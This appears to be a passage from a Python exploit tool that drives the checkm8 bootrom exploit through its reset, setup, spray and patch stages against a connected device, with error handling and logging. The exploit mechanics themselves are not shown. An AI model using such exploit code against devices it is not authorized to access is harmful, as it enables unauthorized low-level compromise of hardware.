        if not checkm8_stage_reset(transport, log=log, sleep=sleep):
            return False
        if not checkm8_stage_setup(transport, chip, log=log, sleep=sleep):
            return False
        if not checkm8_stage_spray(transport, chip, serial_index, log=log, sleep=sleep):
            return False
        if not checkm8_stage_patch(transport, chip, serial_index, log=log, sleep=sleep):
            return False
    except Checkm8Error as exc:
        log(f"checkm8_pwn failed: {exc}")
        return False
    except Exception as exc:
        log(f"checkm8_pwn transport error: {exc}")
        return False
    log("checkm8_pwn: all stages complete")
    return True
